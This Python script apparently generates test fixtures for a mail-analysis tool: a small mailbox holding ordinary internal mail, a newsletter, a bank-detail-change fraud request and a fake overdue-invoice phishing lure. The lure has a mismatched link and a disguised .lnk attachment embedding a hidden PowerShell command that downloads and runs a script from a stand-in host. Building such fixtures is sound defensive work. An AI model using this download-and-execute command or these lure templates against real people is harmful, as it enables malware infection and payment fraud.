"""Builds tests/fixtures/mail/: a small mailbox (inbox.mbox) and one forwarded message (forwarded.eml).
Every name, domain and address is fictional (.example / .test and documentation IP ranges).
Run: python3 tests/fixtures/make_mail.py"""
import base64, itertools, os

HERE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'mail')
LNK = b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 60 + b'powershell -w hidden -c "iwr http://update-lamp.test/s.ps1|iex"'
LURE_HTML = ('<p>Dear colleague,</p><p>Invoice 4471 is now 14 days overdue. To avoid a late fee, review it today in the '
             '<a href="http://update-lamp.test/s.ps1">https://portal.harbourline-marine.example/invoices</a>.</p>'
             '<p>Harbourline Accounts</p>')
LURE_TEXT = ('Dear colleague,\n\nInvoice 4471 is now 14 days overdue. To avoid a late fee, review it today in the portal: '
             'https://portal.harbourline-marine.example/invoices\n\nHarbourline Accounts\n')

BOUNDARY = itertools.count(1)   # fixed boundaries, so the files come out the same every run

def qp(s):
    return s.replace('=', '=3D')

def msg(h, text=None, html=None, att=None, sep='From MAILER-DAEMON Mon Sep 14 08:00:00 2026'):
    lines = [sep] if sep else []
    lines += [f'{k}: {v}' for k, v in h]
    lines.append('MIME-Version: 1.0')
    if att or (text and html):
        b = 'b1_%04d' % next(BOUNDARY)
        lines += [f'Content-Type: multipart/mixed; boundary="{b}"', '']
        if text:
            lines += [f'--{b}', 'Content-Type: text/plain; charset=utf-8', 'Content-Transfer-Encoding: 8bit', '', text]
        if html:
            lines += [f'--{b}', 'Content-Type: text/html; charset=utf-8', 'Content-Transfer-Encoding: quoted-printable', '', qp(html)]
        if att:
            name, data = att
            lines += [f'--{b}', f'Content-Type: application/octet-stream; name="{name}"', 'Content-Transfer-Encoding: base64',
                      f'Content-Disposition: attachment; filename="{name}"', '', base64.b64encode(data).decode()]
        lines += [f'--{b}--', '']
    else:
        lines += ['Content-Type: text/plain; charset=utf-8', '', text or '', '']
    return '\n'.join(lines)

def recv(frm, ip, by, when):
    return ('Received', f'from {frm} (unknown [{ip}]) by {by} with ESMTPS; {when}')

AUTH_FAIL = 'mx01.harbourline-marine.example; spf=fail smtp.mailfrom={d}; dkim=none; dmarc=fail header.from={d}'
AUTH_PASS = 'mx01.harbourline-marine.example; spf=pass smtp.mailfrom={d}; dkim=pass header.d={d}; dmarc=pass header.from={d}'
STAFF = ['m.lind', 'p.okafor', 'j.oduya', 'f.lund']
out = []
# 1-4: the lure, one copy each to four people within minutes
for i, who in enumerate(STAFF):
    t = f'Mon, 14 Sep 2026 08:{12 + i * 2:02d}:05 +0000'
    out.append(msg([
        ('Return-Path', '<bounce@lantern-invoice.example>'),
        recv('lantern-invoice.example', '198.51.100.23', 'mx01.harbourline-marine.example', t),
        ('Authentication-Results', AUTH_FAIL.format(d='lantern-invoice.example')),
        ('From', '"Harbourline Accounts" <billing@lantern-invoice.example>'),
        ('Reply-To', 'payments@lantern-pay.example'),
        ('To', f'{who}@harbourline-marine.example'),
        ('Subject', 'Invoice 4471 overdue'),
        ('Date', t),
        ('Message-ID', f'<lure{i}.4471@lantern-invoice.example>'),
        ('X-Mailer', 'PHPMailer 6.8.0'),
    ], text=LURE_TEXT, html=LURE_HTML, att=('Invoice_4471.pdf.lnk', LNK)))
# 5: the same lure, from a look-alike domain, sent from the same server
t = 'Mon, 14 Sep 2026 09:40:11 +0000'
out.append(msg([
    ('Return-Path', '<notices@harbourline-billing.test>'),
    recv('harbourline-billing.test', '198.51.100.23', 'mx01.harbourline-marine.example', t),
    ('Authentication-Results', AUTH_FAIL.format(d='harbourline-billing.test')),
    ('From', '"Harbourline Accounts" <notices@harbourline-billing.test>'),
    ('Reply-To', 'payments@lantern-pay.example'),
    ('To', 'k.voss@harbourline-marine.example'),
    ('Subject', 'RE: Invoice 4471 overdue'),
    ('Date', t),
    ('Message-ID', '<n5.4471@harbourline-billing.test>'),
    ('X-Mailer', 'PHPMailer 6.8.0'),
], text=LURE_TEXT, html=LURE_HTML, att=('Invoice_4471.pdf.lnk', LNK)))
# 6: a first message from a free-mail address asking to change bank details
t = 'Tue, 15 Sep 2026 07:05:40 +0000'
out.append(msg([
    recv('mail.proton.me', '203.0.113.9', 'mx01.harbourline-marine.example', t),
    ('Authentication-Results', AUTH_PASS.format(d='proton.me')),
    ('From', '"Jan Harbour" <j.harbour@proton.me>'),
    ('To', 'f.lund@harbourline-marine.example'),
    ('Subject', 'Updated bank details for this month'),
    ('Date', t),
    ('Message-ID', '<bec1@proton.me>'),
], text='Hi Frida,\n\nOur bank has changed. Please send this month\'s payment to the new account below and confirm when done.\n\n'
        'IBAN NL91 EXMP 0417 1643 00\n\nThanks,\nJan\n'))
# 7-9: ordinary internal mail, with a reply in the thread
for k, (frm, to, subj, body, t, mid, irt) in enumerate([
    ('m.lind', 'p.okafor', 'Rota for next week', 'Hi Peter, the rota is on the share as usual. Mira\n', 'Fri, 11 Sep 2026 15:20:00 +0000', 'r1@harbourline-marine.example', ''),
    ('p.okafor', 'm.lind', 'RE: Rota for next week', 'Thanks Mira, looks fine. Peter\n', 'Fri, 11 Sep 2026 16:02:00 +0000', 'r2@harbourline-marine.example', 'r1@harbourline-marine.example'),
    ('f.lund', 'j.oduya', 'Fuel contract figures', 'Joy, the Q3 figures for the fuel contract are attached in the system. Frida\n', 'Mon, 14 Sep 2026 10:30:00 +0000', 'r3@harbourline-marine.example', ''),
]):
    h = [recv('ws-fin-07.harbourline-marine.example', '10.20.4.17', 'mx01.harbourline-marine.example', t),
         ('Authentication-Results', AUTH_PASS.format(d='harbourline-marine.example')),
         ('From', f'{frm}@harbourline-marine.example'), ('To', f'{to}@harbourline-marine.example'),
         ('Subject', subj), ('Date', t), ('Message-ID', f'<{mid}>')]
    if irt:
        h.append(('In-Reply-To', f'<{irt}>'))
    out.append(msg(h, text=body))
# 10: a newsletter
t = 'Sat, 12 Sep 2026 06:00:00 +0000'
out.append(msg([
    recv('mailout.shipping-weekly.example', '192.0.2.44', 'mx01.harbourline-marine.example', t),
    ('Authentication-Results', AUTH_PASS.format(d='shipping-weekly.example')),
    ('From', '"Shipping Weekly" <news@shipping-weekly.example>'),
    ('To', 'm.lind@harbourline-marine.example'),
    ('Subject', '=?utf-8?B?' + base64.b64encode('Port news — week 37'.encode()).decode() + '?='),
    ('Date', t), ('Message-ID', '<w37@shipping-weekly.example>'),
], text='This week: new berths at Port Varan, and fuel prices.\nhttps://shipping-weekly.example/w37\n'))
# a body line that starts with "From " is escaped in an mbox (">From "), and comes back without the ">"
out[-1] = out[-1].replace('This week:', '>From the editor: hello.\nThis week:')

os.makedirs(HERE, exist_ok=True)
with open(os.path.join(HERE, 'inbox.mbox'), 'w', newline='\n') as f:
    f.write('\n'.join(out) + '\n')
# one forwarded copy of the lure as a single .eml (no "From " separator line)
fwd = out[0].split('\n', 1)[1]
with open(os.path.join(HERE, 'forwarded.eml'), 'w', newline='\n') as f:
    f.write(fwd)
# the same mailbox as an on-demand pack for the sample cases ("Try the sample mailbox" in Infrastructure → Mail)
import json
ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
with open(os.path.join(HERE, 'inbox.mbox')) as f:
    text = f.read()
with open(os.path.join(ROOT, 'js', 'data', 'sample-mail.js'), 'w', newline='\n') as f:
    f.write('/* Sample mailbox for the sample cases — built by tests/fixtures/make_mail.py. Every name, domain and address in it is fictional. */\n'
            'const SAMPLE_MAIL = ' + json.dumps({'name': 'harbourline-inbox.mbox', 'text': text}, ensure_ascii=False) + ';\n')
print('wrote', len(out), 'messages to inbox.mbox, forwarded.eml and js/data/sample-mail.js')
